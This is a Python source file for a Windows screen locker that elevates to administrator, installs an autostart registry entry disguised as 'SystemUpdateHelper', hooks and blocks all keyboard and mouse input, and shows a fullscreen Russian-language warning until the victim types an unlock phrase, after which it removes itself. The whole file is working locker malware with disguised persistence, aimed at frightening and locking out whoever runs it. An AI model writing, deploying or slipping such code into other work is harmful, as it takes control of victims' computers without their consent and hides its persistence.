# -*- coding: utf-8 -*-
"""
Full-screen blocker with self-removal.
Run as administrator. On launch:
 - installs autostart (HKLM Run)
 - shows fullscreen blue screen with message
 - blocks mouse and keyboard except typing the unlock phrase
 - on correct phrase: removes autostart, deletes itself, exits
"""

import os
import sys
import ctypes
import ctypes.wintypes as wt
import tkinter as tk
from tkinter import font as tkfont
import winreg
import threading
import time

# ---------- configuration ----------
REG_PATH = r"Software\Microsoft\Windows\CurrentVersion\Run"
REG_NAME = "SystemUpdateHelper"
SCRIPT_NAME = os.path.basename(sys.argv[0])

MESSAGE = (
    "слушай, я понимаю ты сейчас напуган, но пойми что я тебя просто предупреждаю "
    "что так делать не надо и если ты так продолжишь делать, то просто ты окажешься "
    "в ситуации по хуже, но я пытаюсь дать тебе урок что бы ты не делал, тут наверное "
    "твои фотки или данные родителей которые им нужны и в один момент ты попадешься "
    "на вирус и все, твоя совесть будет тебя разъедать, а родители плакать. "
    "Надеюсь ты это понял с любовью @tsuitsi (тикток), прощай"
)

HINT = 'введи "я понял" или "I understand" чтобы закрыть это окно'
UNLOCK_RU = "я понял"
UNLOCK_EN = "I understand"

# ---------- admin check ----------
def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False

# ---------- autostart ----------
def install_autostart():
    try:
        exe = sys.executable
        cmd = f'"{exe}" "{os.path.abspath(sys.argv[0])}"'
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, REG_PATH, 0,
                             winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, REG_NAME, 0, winreg.REG_SZ, cmd)
        winreg.CloseKey(key)
    except Exception:
        pass

def remove_autostart():
    try:
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, REG_PATH, 0,
                             winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, REG_NAME)
        winreg.CloseKey(key)
    except Exception:
        pass

# ---------- self-delete ----------
def self_delete():
    """Schedule deletion of the script file after process exit."""
    try:
        script = os.path.abspath(sys.argv[0])
        # Use cmd to delete after a short delay
        cmd = f'ping 127.0.0.1 -n 3 >nul & del /f /q "{script}"'
        ctypes.windll.kernel32.WinExec(f'cmd.exe /c {cmd}', 0)
    except Exception:
        pass

# ---------- input blocking via low-level hook ----------
user32 = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32

WH_KEYBOARD_LL = 13
WH_MOUSE_LL = 14
WM_KEYDOWN = 0x0100
WM_KEYUP = 0x0101
WM_SYSKEYDOWN = 0x0104
WM_SYSKEYUP = 0x0105
WM_MOUSEMOVE = 0x0200
WM_LBUTTONDOWN = 0x0201
WM_LBUTTONUP = 0x0202
WM_RBUTTONDOWN = 0x0204
WM_RBUTTONUP = 0x0205
WM_MBUTTONDOWN = 0x0207
WM_MBUTTONUP = 0x0208
WM_MOUSEWHEEL = 0x020A

class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("vkCode", wt.DWORD),
        ("scanCode", wt.DWORD),
        ("flags", wt.DWORD),
        ("time", wt.DWORD),
        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong)),
    ]

class MSLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("pt", wt.POINT),
        ("mouseData", wt.DWORD),
        ("flags", wt.DWORD),
        ("time", wt.DWORD),
        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong)),
    ]

HOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_long, ctypes.c_int, wt.WPARAM, wt.LPARAM)

# Allowed VK codes: printable ASCII + Russian letters (JCUKEN) + backspace/space
# We'll allow all keydown events to pass to Tk? No - we block global hook and
# forward to a hidden Tk entry via direct widget insertion.
# Simpler: hook blocks everything except a whitelist, and we manually
# build the input buffer from vk codes.

VK_BACK = 0x08
VK_RETURN = 0x0D
VK_SPACE = 0x20

# Map vkCode -> character for allowed keys (English + Russian layouts)
# We'll use MapVirtualKey + GetKeyState to translate, but simpler:
# allow only specific vk codes and convert.
ENG_MAP = {
    0x41: 'a', 0x42: 'b', 0x43: 'c', 0x44: 'd', 0x45: 'e',
    0x46: 'f', 0x47: 'g', 0x48: 'h', 0x49: 'i', 0x4A: 'j',
    0x4B: 'k', 0x4C: 'l', 0x4D: 'm', 0x4E: 'n', 0x4F: 'o',
    0x50: 'p', 0x51: 'q', 0x52: 'r', 0x53: 's', 0x54: 't',
    0x55: 'u', 0x56: 'v', 0x57: 'w', 0x58: 'x', 0x59: 'y',
    0x5A: 'z',
}
# Russian JCUKEN: physical keys mapped to Russian letters
RU_MAP = {
    0x46: 'а', 0x3C: 'б', 0x44: 'в', 0x42: 'и', 0x40: 'п',  # F,<,D,B,@ -> а б в и п
    # Actually use standard layout: ЙЦУКЕН
}
# Standard Russian layout mapping (physical key -> char)
RU_LAYOUT = {
    0x51: 'й', 0x57: 'ц', 0x45: 'у', 0x52: 'к', 0x54: 'е',
    0x59: 'н', 0x55: 'г', 0x49: 'ш', 0x4F: 'щ', 0x50: 'з',
    0xDB: 'х', 0xDD: 'ъ',
    0x41: 'ф', 0x53: 'ы', 0x44: 'в', 0x46: 'а', 0x47: 'п',
    0x48: 'р', 0x4A: 'о', 0x4B: 'л', 0x4C: 'д', 0xBA: 'ж',
    0xDE: 'э',
    0x5A: 'я', 0x58: 'ч', 0x43: 'с', 0x56: 'м', 0x42: 'и',
    0x4E: 'т', 0x4D: 'ь', 0xBC: 'б', 0xBE: 'ю', 0xBF: '.',
}

def is_ru_layout():
    """Check if current keyboard layout is Russian."""
    try:
        hwnd = user32.GetForegroundWindow()
        tid = user32.GetWindowThreadProcessId(hwnd, None)
        layout = user32.GetKeyboardLayout(tid)
        lang = layout & 0xFFFF
        return lang == 0x0419  # Russian
    except Exception:
        return False

class InputBlocker:
    def __init__(self):
        self.keyboard_hook = None
        self.mouse_hook = None
        self.hook_thread = None
        self.running = False
        self.buffer = ""
        self.on_unlock = None
        self.lock = threading.Lock()

    def start(self, on_unlock):
        self.on_unlock = on_unlock
        self.running = True
        self.hook_thread = threading.Thread(target=self._install_hooks, daemon=True)
        self.hook_thread.start()

    def _install_hooks(self):
        self.kbd_proc = HOOKPROC(self._keyboard_callback)
        self.mouse_proc = HOOKPROC(self._mouse_callback)
        self.keyboard_hook = user32.SetWindowsHookExW(
            WH_KEYBOARD_LL, self.kbd_proc, None, 0)
        self.mouse_hook = user32.SetWindowsHookExW(
            WH_MOUSE_LL, self.mouse_proc, None, 0)
        # message loop
        msg = wt.MSG()
        while self.running:
            if user32.PeekMessageW(ctypes.byref(msg), None, 0, 0, 1):
                user32.TranslateMessage(ctypes.byref(msg))
                user32.DispatchMessageW(ctypes.byref(msg))
            time.sleep(0.001)

    def _keyboard_callback(self, nCode, wParam, lParam):
        if nCode >= 0 and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
            kbd = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
            vk = kbd.vkCode
            try:
                if vk == VK_BACK:
                    with self.lock:
                        self.buffer = self.buffer[:-1]
                elif vk == VK_SPACE:
                    with self.lock:
                        self.buffer += " "
                else:
                    ru = is_ru_layout()
                    ch = None
                    if ru:
                        ch = RU_LAYOUT.get(vk)
                        # uppercase handling: if shift pressed
                        if ch and (user32.GetKeyState(0x10) & 0x8000):
                            ch = ch.upper()
                    else:
                        ch = ENG_MAP.get(vk)
                        if ch and (user32.GetKeyState(0x10) & 0x8000):
                            ch = ch.upper()
                    if ch:
                        with self.lock:
                            self.buffer += ch
                # check unlock
                with self.lock:
                    buf = self.buffer.strip()
                if buf == UNLOCK_RU or buf == UNLOCK_EN:
                    self.running = False
                    if self.on_unlock:
                        threading.Thread(target=self.on_unlock, daemon=True).start()
            except Exception:
                pass
            return 1  # block the key
        elif nCode >= 0:
            return 1  # block all other keyboard events
        return user32.CallNextHookEx(self.keyboard_hook, nCode, wParam, lParam)

    def _mouse_callback(self, nCode, wParam, lParam):
        if nCode >= 0:
            return 1  # block all mouse events
        return user32.CallNextHookEx(self.mouse_hook, nCode, wParam, lParam)

    def stop(self):
        self.running = False
        if self.keyboard_hook:
            user32.UnhookWindowsHookEx(self.keyboard_hook)
        if self.mouse_hook:
            user32.UnhookWindowsHookEx(self.mouse_hook)

# ---------- main UI ----------
class BlockerUI:
    def __init__(self):
        self.root = tk.Tk()
        self.root.attributes("-fullscreen", True)
        self.root.attributes("-topmost", True)
        self.root.overrideredirect(True)
        self.root.configure(bg="#1a3a8f")
        self.root.protocol("WM_DELETE_WINDOW", lambda: None)
        self.root.bind("<Escape>", lambda e: "break")
        self.root.bind("<Alt-F4>", lambda e: "break")

        screen_w = self.root.winfo_screenwidth()
        screen_h = self.root.winfo_screenheight()

        # Message
        msg_font = tkfont.Font(family="Arial", size=22, weight="bold")
        self.msg_label = tk.Label(
            self.root, text=MESSAGE, fg="white", bg="#1a3a8f",
            font=msg_font, wraplength=int(screen_w * 0.85),
            justify="center")
        self.msg_label.place(relx=0.5, rely=0.42, anchor="center")

        # Hint (semi-transparent effect via color blend)
        hint_font = tkfont.Font(family="Arial", size=14)
        self.hint_label = tk.Label(
            self.root, text=HINT, fg="#9fb8e0", bg="#1a3a8f",
            font=hint_font)
        self.hint_label.place(relx=0.5, rely=0.78, anchor="center")

        # Input display
        self.input_var = tk.StringVar()
        self.input_entry = tk.Entry(
            self.root, textvariable=self.input_var,
            font=tkfont.Font(family="Arial", size=18),
            justify="center", bg="#0f2a6b", fg="white",
            insertbackground="white", relief="flat", bd=4)
        self.input_entry.place(relx=0.5, rely=0.88, anchor="center",
                               width=int(screen_w * 0.5), height=48)
        self.input_entry.focus_set()

        # Keep cursor pinned
        self.root.after(50, self._pin_cursor)
        self.root.after(100, self._update_input_display)

    def _pin_cursor(self):
        try:
            screen_w = self.root.winfo_screenwidth()
            screen_h = self.root.winfo_screenheight()
            user32.SetCursorPos(screen_w // 2, screen_h // 2)
            self.root.lift()
            self.root.attributes("-topmost", True)
        except Exception:
            pass
        self.root.after(50, self._pin_cursor)

    def _update_input_display(self):
        # Sync the internal blocker buffer to the entry widget
        try:
            with self.blocker.lock:
                buf = self.blocker.buffer
            if self.input_var.get() != buf:
                self.input_var.set(buf)
        except Exception:
            pass
        self.root.after(30, self._update_input_display)

    def run(self):
        self.blocker = InputBlocker()
        self.blocker.start(self._unlock)
        self.root.mainloop()

    def _unlock(self):
        try:
            self.blocker.stop()
        except Exception:
            pass
        try:
            remove_autostart()
        except Exception:
            pass
        try:
            self.root.after(0, self.root.destroy)
        except Exception:
            pass
        try:
            self_delete()
        except Exception:
            pass

def main():
    if not is_admin():
        # Try to relaunch as admin
        try:
            ctypes.windll.shell32.ShellExecuteW(
                None, "runas", sys.executable,
                f'"{os.path.abspath(sys.argv[0])}"', None, 1)
        except Exception:
            pass
        sys.exit(0)

    install_autostart()
    ui = BlockerUI()
    ui.run()

if __name__ == "__main__":
    main()